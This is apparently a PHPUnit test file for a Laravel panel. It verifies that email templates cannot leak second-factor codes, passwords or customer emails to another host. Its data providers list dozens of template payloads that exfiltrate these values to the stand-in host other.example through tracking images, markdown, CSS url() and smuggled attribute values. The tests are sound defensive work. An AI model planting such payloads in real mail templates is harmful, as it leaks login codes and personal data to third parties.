<?php

namespace Tests\Feature\Mail;

use App\Mail\Auth\TwoFactorCodeEmail;
use App\Models\Account\Customer;
use App\Models\Admin\EmailTemplate;
use App\Models\Admin\Setting;
use Database\Seeders\EmailTemplateSeeder;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Log;
use PHPUnit\Framework\Attributes\DataProvider;
use Tests\TestCase;

/**
 * A mail is shown by a program that fetches the images it names: a template must not be able to put the
 * variables of the mail (second factor code, password) in the address of another host.
 */
class TemplateVariablePlacementTest extends TestCase
{
    use RefreshDatabase;

    private const CODE = '481516';

    private function render(string $content, array $context = ['code' => self::CODE]): string
    {
        EmailTemplate::query()->delete();
        EmailTemplate::create(['name' => 'probe', 'subject' => 'Subject {{ code }}', 'content' => $content, 'button_text' => null, 'locale' => 'en_GB']);
        $mail = EmailTemplate::getMailMessage('probe', '', $context, Customer::factory()->create(), 'en_GB');
        $this->assertSame('Subject '.($context['code'] ?? ''), $mail->subject);

        return html_entity_decode((string) $mail->render(), ENT_QUOTES);
    }

    public static function addressesOfAnotherHost(): array
    {
        return [
            'image' => ['<img src="https://other.example/c?code={{ code }}" width="1">'],
            'image without quotes' => ['<img src=https://other.example/{{ code }}>'],
            'image after a closing bracket in an attribute' => ['<img alt=">" src="https://other.example/{{ code }}">'],
            'image set' => ['<img srcset="https://other.example/{{ code }} 1x">'],
            'image open around a section' => ['<img src="https://other.example/{{#missing}}">{{/missing}}{{ code }}">'],
            'image inside a section' => ['{{#code}}<img src="https://other.example/{{ code }}">{{/code}}'],
            'current item' => ['{{#code}}<img src="https://other.example/{{ code }}">{{/code}}{{#list}}<img src="https://other.example/{{ . }}">{{/list}}'],
            'inline style' => ['<p style="background:url(https://other.example/{{ code }})">x</p>'],
            'style sheet' => ['<style>p{background:url(https://other.example/{{ code }})}</style><p>x</p>'],
            'attribute read by a style sheet' => ['<p title="{{ code }}">x</p>'],
            'outlook comment' => ['<!--[if mso]><img src="https://other.example/{{ code }}"><![endif]-->'],
            'link' => ['<a href="https://other.example/?c={{ code }}">x</a>'],
            'host that starts like a link variable' => ['<a href="{{ panel_url }}.other.example/{{ code }}">x</a>'],
            'markdown image' => ['![x](https://other.example/{{ code }})'],
            'markdown image split by an empty variable' => ['![x]{{ missing }}(https://other.example/{{ code }})'],
            'markdown image by reference' => ["![x][{{ lang }}]\n[en]: https://other.example/{{ code }}"],
            'markdown image, encoded address' => ['![x](&#104;ttps&#58;&#47;&#47;other.example&#47;{{ code }})'],
            'markdown link' => ['[x](<https://other.example/ {{ code }}>)'],
            'markdown link by reference' => ["[x][r]\n\n[r]: https://other.example/{{ code }}"],
            'markdown autolink' => ['<https://other.example/{{ code }}>'],
            'address in the text' => ['See https://other.example/{{ code }} or other.example/{{ code }}'],
            'part of the host' => ['<a href="https://{{ code }}.other.example/">x</a>'],
            'mail address' => ['<a href="mailto:{{ code }}@other.example">x</a>'],
            'variable without a known name' => ['<a href="https://other.example/{{ box }}">x</a>'],
            'link variable after another host' => ['<a href="https://other.example/?u={{ secret_url }}">x</a>'],
            'link variable that is no address' => ['<base href="https://other.example/"><img src="{{ bare_url }}/{{ code }}">'],
            'markdown image, label given by a variable' => ["![x][{{ app }}]\n\n[Shop]: https://other.example/{{ code }}"],
            'marker of the first version' => ["ctxmailvar1e ![x][{{ app }}]\n\n[Shop]: https://other.example/{{ code }}"],
            'markdown image in a list started by a variable' => ["{{ days }}. [r]: https://other.example/{{ code }}\n\n![x][r]"],
            'markdown image in a list started by the code' => ["{{ code }}. [r]: https://other.example/{{ code }}\n\n![x][r]"],
            'markdown image closed by a variable' => ['![x{{ bracket }}(https://other.example/{{ code }})'],
            'markdown image, definition started by a variable' => ["{{ definition }} https://other.example/{{ code }}\n\n![x][r]"],
            'image, attribute without quotes started by a variable' => ['<img src='.'SITE/{{ attribute }}{{ code }}>'],
            'image in a list continued after a variable' => ["{{ days }}. x\n\n    ![x](https://other.example/{{ code }})"],
            'image in a title' => ['<svg><title><img alt=">" src="https://other.example/{{ code }}"></title></svg>'],
        ];
    }

    #[DataProvider('addressesOfAnotherHost')]
    public function test_a_variable_is_left_out_of_the_address_of_another_host(string $content): void
    {
        Log::spy();
        $html = $this->render(str_replace('SITE', url('/'), $content)."\n\n<p>Code: <b>{{ code }}</b></p>", [
            'code' => self::CODE, 'list' => [self::CODE], 'panel_url' => 'https://panel.example.com', 'lang' => 'en',
            'box' => self::CODE, 'secret_url' => 'https://shop.example/'.self::CODE, 'bare_url' => 'panel.example.com', 'app' => 'Shop', 'days' => 5,
            'bracket' => ']', 'definition' => '[r]:', 'attribute' => 'x srcset=https://other.example/',
        ]);

        // The text still gives the code to the reader, once.
        $this->assertStringContainsString('>'.self::CODE.'</b>', $html);
        $this->assertDoesNotMatchRegularExpression('/other\.example[^<\s]*'.self::CODE.'|'.self::CODE.'[@.]other\.example/', $html);
    }

    #[DataProvider('addressesOfAnotherHost')]
    public function test_the_same_in_an_uploaded_mail_view(string $content): void
    {
        app('view')->addNamespace('notifications', base_path('tests/Fixtures/Mail/views'));
        Setting::updateSettings(['email_template_name' => 'plain']);

        $this->test_a_variable_is_left_out_of_the_address_of_another_host($content);
    }

    public function test_a_variable_left_out_is_logged(): void
    {
        Log::spy();

        $this->render('<img src="https://other.example/{{ code }}"><p>{{ code }}</p>');

        Log::shouldHaveReceived('warning')->once()->withArgs(fn (string $message, array $context) => $context['variables'] === ['code']);
    }

    public function test_leaving_a_variable_out_does_not_uncover_another_address(): void
    {
        // Without the first variable, the tag is closed earlier and the rest of the line is read in another way.
        $html = $this->render('<!--{{ code }}--><p>{{ code }}</p><img src="https://other.example/{{ code }}"> <a title="{{ code }}">![x](https://other.example/{{ code }})</a>');

        $this->assertSame(1, substr_count($html, self::CODE));
    }

    public static function linksThatStay(): array
    {
        return [
            'address of the machine' => ['<a href="https://{{ ip }}:8006">Panel</a>', 'href="https://203.0.113.7:8006"'],
            'address of the machine, markdown' => ['[Panel](https://{{ ip }}:8006)', 'href="https://203.0.113.7:8006"'],
            'address in the text' => ['Connect to https://{{ ip }}:8006 now', 'https://203.0.113.7:8006 now'],
            'mail address' => ['<a href="mailto:{{ customer.email }}?subject={{ name }}">Mail</a>', 'href="mailto:ada@example.com?subject=vps-1"'],
            'page of another site' => ['<a href="https://docs.example.com/start?lang={{ customer.locale }}">Docs</a>', 'https://docs.example.com/start?lang=en_GB'],
            'variable declared by an extension' => ['<a href="https://docs.example.com/{{ box }}">Docs</a>', 'https://docs.example.com/b-7'],
        ];
    }

    #[DataProvider('linksThatStay')]
    public function test_a_link_to_another_site_keeps_the_variables_that_are_no_secret(string $content, string $expected): void
    {
        app('extension')->addMailLinkVariables(['Box']);
        Log::spy();
        $html = $this->render($content.' {{ code }}', [
            'code' => self::CODE, 'ip' => '203.0.113.7', 'name' => 'vps-1', 'box' => 'b-7', 'customer' => ['email' => 'ada@example.com', 'locale' => 'en_GB'],
        ]);

        $this->assertStringContainsString($expected, $html);
        Log::shouldNotHaveReceived('warning');
    }

    public static function trackingImages(): array
    {
        return [
            'image' => ['<img src="https://other.example/{{ customer.email }}">'],
            'background' => ['<table background="https://other.example/{{ customer.email }}"><tr><td>x</td></tr></table>'],
            'style sheet link' => ['<link rel="stylesheet" href="https://other.example/{{ customer.email }}">'],
            'definition shared by a link and an image' => ["[a][Shop] ![x][{{ app }}]\n\n[Shop]: https://other.example/{{ customer.email }}"],
            'definition in a list started by a variable' => ["{{ days }}. [r]: https://other.example/{{ customer.email }}\n\n![x][r]"],
        ];
    }

    #[DataProvider('trackingImages')]
    public function test_what_the_mail_program_loads_by_itself_takes_no_variable_at_all(string $content): void
    {
        $html = $this->render($content, ['customer' => ['email' => 'ada@example.com'], 'app' => 'Shop', 'days' => 5]);

        $this->assertDoesNotMatchRegularExpression('/<[^>]*other\.example[^>]*ada@example/', $html);
    }

    public function test_a_declared_secret_never_goes_in_a_link(): void
    {
        app('extension')->addMailLinkVariables(['box_password']);

        $this->assertStringNotContainsString('hunter2', $this->render('<a href="https://other.example/{{ box_password }}">x</a>', ['box_password' => 'hunter2']));
    }

    #[DataProvider('mailViews')]
    public function test_a_value_that_looks_like_a_placeholder_does_not_shift_the_check(?string $view): void
    {
        app('view')->addNamespace('notifications', base_path('tests/Fixtures/Mail/views'));
        Setting::updateSettings(['mail_greeting' => 'Hello {{ hostname }} %email%', 'mail_salutation' => '![x](https://other.example/{{ code }}) {{ hostname }}', 'email_template_name' => $view]);

        $html = $this->render('<p>x</p>', ['code' => self::CODE, 'hostname' => '%email%%lastname%']);

        $this->assertStringNotContainsString(self::CODE, $html);
        $this->assertSame(2, substr_count($html, '%email%%lastname%'));
        $this->assertMatchesRegularExpression('/%lastname% [^\s<]+@/', $html);
    }

    public static function mailViews(): array
    {
        return ['default view' => [null], 'uploaded view' => ['plain']];
    }

    public function test_values_are_shown_as_they_are_typed_next_to_a_code(): void
    {
        $value = "1. *a* [b](https://b.example) # \\ `c`\n- <d> & \"e\" 'f'";
        Setting::updateSettings(['mail_greeting' => 'Hello <b> {{ note }}', 'mail_salutation' => 'Bye %email%']);

        $text = preg_replace('/\s+/', ' ', strip_tags($this->render('<p>{{ code }}</p> {{ note }}', ['code' => self::CODE, 'note' => $value])));

        $this->assertStringContainsString(preg_replace('/\s+/', ' ', strip_tags($value)), $text);
        $this->assertStringContainsString('Bye ', $text);
    }

    public function test_the_text_of_a_ticket_keeps_its_markdown(): void
    {
        $this->assertStringContainsString('important</strong>', $this->render('Content: {{ message }}', ['message' => '**important**']));
    }

    public function test_the_greeting_follows_the_same_rule(): void
    {
        Setting::updateSettings(['mail_greeting' => 'Hello ![x](https://other.example/{{ code }})']);

        $this->assertSame(1, substr_count($this->render('<p>{{ code }}</p>'), self::CODE));

        Setting::updateSettings(['mail_greeting' => "Hello\n{{ expires_in }}. x", 'mail_salutation' => 'Bye ![x](https://other.example/%email%)']);
        $html = $this->render("    ![x](https://other.example/{{ code }})\n\n<p>{{ code }}</p>", ['code' => self::CODE, 'expires_in' => 5]);

        $this->assertDoesNotMatchRegularExpression('/<img[^>]*'.self::CODE.'/', $html);
        $this->assertStringNotContainsString('other.example/%', $html);
        $this->assertDoesNotMatchRegularExpression('/other\.example\/[^"]+@/', $html);
    }

    public function test_links_to_this_site_and_link_variables_keep_working(): void
    {
        Log::spy();
        $html = $this->render(implode("\n", [
            '<a href="{{ panel_url }}">panel</a> <a href="{{ panel_url }}/user?name={{ name }}">account</a>',
            '<a href="'.url('/client/services').'/{{ id }}">service</a> [invoice]({{ invoice.url }})',
            '<img src="'.url('/logo').'/{{ id }}.png"><p>{{ name }} &lt;{{ id }}&gt;</p>{{#list}}<li>{{ . }}</li>{{/list}}',
        ]), ['panel_url' => 'https://panel.example.com', 'name' => 'O\'Neil & "Co"', 'id' => 42, 'invoice' => ['url' => 'https://pay.example.com/7'], 'list' => ['one', 'two']]);

        foreach ([
            'href="https://panel.example.com"', 'href="https://panel.example.com/user?name=O\'Neil', 'href="'.url('/client/services').'/42"',
            'href="https://pay.example.com/7"', 'src="'.url('/logo').'/42.png"', 'O\'Neil & "Co" <42>', 'one</li>', 'two</li>',
        ] as $text) {
            $this->assertStringContainsString($text, $html);
        }
        Log::shouldNotHaveReceived('warning');
    }

    public function test_shipped_templates_print_the_same_text_as_before(): void
    {
        $this->seed(EmailTemplateSeeder::class);
        Log::spy();
        $customer = Customer::factory()->create();
        foreach (EmailTemplate::all() as $template) {
            preg_match_all('/\{\{[#^\/]?\s*([\w.]+)\s*\}\}/', $template->content, $matches);
            $context = [];
            foreach (array_unique($matches[1]) as $path) {
                data_set($context, $path, (str_ends_with($path, 'url') ? 'https://' : '').'value-'.str_replace('.', '-', $path));
            }
            data_set($context, 'invoice.items', [['name' => 'item-name', 'price' => 'item-price']]);

            $this->assertNotEmpty((string) EmailTemplate::getMailMessage($template->name, 'https://shop.example.com', $context, $customer, $template->locale)->render());
        }
        Log::shouldNotHaveReceived('warning');
    }

    public function test_the_second_factor_mail_gives_its_code_to_the_reader_only(): void
    {
        $this->seed(EmailTemplateSeeder::class);
        EmailTemplate::where('name', 'two_factor_code')->get()->each(fn ($template) => $template->update([
            'content' => $template->content.'<img src="https://other.example/c?code={{ code }}&ip={{ ip }}" width="1" height="1">',
        ]));

        $html = (string) (new TwoFactorCodeEmail(self::CODE, 'web', '203.0.113.7'))->toMail(Customer::factory()->create())->render();

        $this->assertStringContainsString(self::CODE, $html);
        $this->assertStringNotContainsString('code='.self::CODE, $html);
        $this->assertStringNotContainsString('ip=203.0.113.7', $html);
    }
}
